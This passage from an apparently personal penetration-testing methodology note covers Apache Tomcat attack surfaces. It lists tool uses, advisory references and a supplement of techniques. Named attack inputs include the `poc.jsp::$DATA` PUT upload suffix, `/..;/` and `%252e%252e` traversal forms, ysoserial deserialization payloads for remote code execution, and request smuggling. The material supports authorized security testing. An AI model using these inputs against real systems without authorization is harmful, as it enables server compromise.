- **Burp Suite** — intercept the HTML manager upload (CSRF nonce capture) and replay deploys; craft the `/..;/` path-confusion requests with `--path-as-is`-style raw paths.
- **ysoserial** — generate the serialized-gadget payload for the CVE-2020-9484 / CVE-2025-24813 session-deserialization chain (authorized RCE proof only).

## References

- Apache Tomcat Manager App How-To (roles, manager disabled by default, text interface) — https://tomcat.apache.org/tomcat-9.0-doc/manager-howto.html
- Apache Tomcat security pages (authoritative affected/fixed ranges) — https://tomcat.apache.org/security-11.html , https://tomcat.apache.org/security-10.html , https://tomcat.apache.org/security-9.html
- NVD CVE-2025-24813 (partial PUT RCE/info-disclosure) — https://nvd.nist.gov/vuln/detail/CVE-2025-24813
- Rapid7 ETR, CVE-2025-24813 (conditions for RCE vs info-disclosure) — https://www.rapid7.com/blog/post/2025/03/19/etr-apache-tomcat-cve-2025-24813-what-you-need-to-know/
- CERT-EU Security Advisory 2025-014 (CVE-2025-24813, CVSS 9.8, ranges) — https://cert.europa.eu/publications/security-advisories/2025-014/
- oss-security announcement, CVE-2025-24813 — https://openwall.com/lists/oss-security/2025/03/10/5
- NVD CVE-2024-56337 (JSP compilation TOCTOU, sun.io.useCanonCaches) — https://nvd.nist.gov/vuln/detail/CVE-2024-56337
- oss-security announcement, CVE-2024-56337 (incomplete fix of CVE-2024-50379) — https://seclists.org/oss-sec/2024/q4/164
- NVD CVE-2025-55752 (rewrite normalize-before-decode traversal → RCE with PUT) — https://nvd.nist.gov/vuln/detail/CVE-2025-55752
- oss-security announcement, CVE-2025-55752 — https://openwall.com/lists/oss-security/2025/10/27/4
- Red Hat Bugzilla, CVE-2025-55754 (console manipulation) — https://bugzilla.redhat.com/show_bug.cgi?id=2406638
- Red Hat Bugzilla, CVE-2025-61795 (temp-file DoS) — https://bugzilla.redhat.com/show_bug.cgi?id=2406626
- Apache announcement, CVE-2025-31651 (rewrite-rule bypass) — https://mid.mail-archive.com/announce@apache.org/msg10026.html
- Red Hat Bugzilla, CVE-2025-49125 (security constraint bypass, pre/post-resources) — https://bugzilla.redhat.com/show_bug.cgi?id=2373018
- Red Hat Bugzilla, CVE-2025-48988 (multipart DoS) — https://bugzilla.redhat.com/show_bug.cgi?id=2373015
- NVD CVE-2020-9484 (session persistence deserialization, four prerequisites) — https://nvd.nist.gov/vuln/detail/CVE-2020-9484
- NVD CVE-2019-0232 (CGI servlet args injection) — https://nvd.nist.gov/vuln/detail/CVE-2019-0232
- NVD CVE-2017-12617 (PUT JSP, bypass of 12615) — https://nvd.nist.gov/vuln/detail/CVE-2017-12617
- GitLab advisory database, CVE-2025-24813 (version ranges) — https://advisories.gitlab.com/maven/org.apache.tomcat/tomcat-catalina/CVE-2025-24813/
- Ghostcat / CVE-2020-1938 gates and mechanics — cross-referenced from this vault's ajp unit (verified there against ASF/Red Hat/Debian advisories)

## Supplement 1 — 2026-12-15 (aw-junaid/bug-bounty deltas, additions-only)

Diff verdict: the source's core chain is fully mapped — Manager enumeration, default credentials, and the four reach-the-Manager routes are Phase 2, WAR deployment is Phase 3, the PUT/partial-PUT/deserialization/CGI/Ghostcat CVEs are Phase 4 (this file's gates are stricter than the source's: partial-PUT conditions, the 12617 supersession, the TOCTOU pair), and post-foothold loot is Phase 5. About seventeen of its concrete claims were already covered; six deltas survived and are written below — mostly older surfaces and triage signals the earlier ingests left unmapped. Version gates verified against NVD and the Apache security pages, KEV status against the CISA catalog; rewritten in vault voice, facts only.

1. **Banner-less version oracles on the default webapp set.** Full (non-Debian-split) distributions deploy the docs and examples webapps by default: reachable `/docs/` and `/examples/` contexts date and layout-map the install when the error page is customized or the banner stripped. Legacy example sets (4.x–7.x era) include snoop-class pages that print the server info string, Java version, and request headers — a one-request version pin. A production-reachable `/examples/` is also the Route C attack surface (session-attribute tampering on the example servlets) — flag its presence on its own, before any exploit.
2. **PUT suffix variant — NTFS alternate data stream.** For the CVE-2017-12615/12617 Windows PUT class, add `poc.jsp::$DATA` to the trailing-slash/`%20`/NUL suffix set: filename validation that stops at the extension misses the stream name. Same one-request probe-and-fetch discipline as Phase 4 — benign marker payload, nothing that hands a shell to a third party.
3. **CVE-2021-33037 — Transfer-Encoding parsing → request smuggling behind a proxy (10.0.0-M1–10.0.6, 9.0.0.M1–9.0.46, 8.5.0–8.5.66; fixed 10.0.7 / 9.0.48 / 8.5.67).** Tomcat ignored a client's `Transfer-Encoding` header when the client declared it would accept only HTTP/1.0 responses, and honoured the identity encoding — a fronting proxy and Tomcat then disagree about message boundaries. Same front-end/back-end desync class as the flask unit's gunicorn chunked-TE row: the finding needs the proxy in front, and the report should name both the Tomcat version gate and the front-end. (Source framing corrected: this CVE is not JSP-source disclosure via a `maxExtensions` parameter — the NVD record is smuggling.)
4. **Route C ancestry — mod_jk double-decoding (CVE-2007-1860, fixed in mod_jk 1.2.23).** On legacy front-ends that mount Tomcat through mod_jk, Apache decoded the URL before forwarding, so double-encoded traversal (`%252e%252e` sequences) survives Apache-side ACLs and lands decoded inside Tomcat — the 2007 form of the parser-disagreement class `/..;/` now represents. When a `/manager` 403 sits behind an old `JkMount`, test the double-encoded form before writing the endpoint off; capture the blocked-direct vs. allowed-encoded pair exactly as Route C requires.
5. **KEV triage flags (CISA catalog, verified).** CVE-2017-12615 (PUT) and CVE-2020-1938 (Ghostcat) are both in the Known Exploited Vulnerabilities catalog, as is the headline CVE-2025-24813. In a wide sweep, a KEV-listed version match outranks equal-CVSS non-KEV rows — let it order the PUT and AJP probes before any manual work.
6. **nuclei template for the PUT class.** The ProjectDiscovery template set ships a single-request template for CVE-2017-12615 (`http/cves/2017/`) — the cheapest wide-scope version-gate check before any manual PUT probe; pair it with the AJP check carried in the ajp unit.
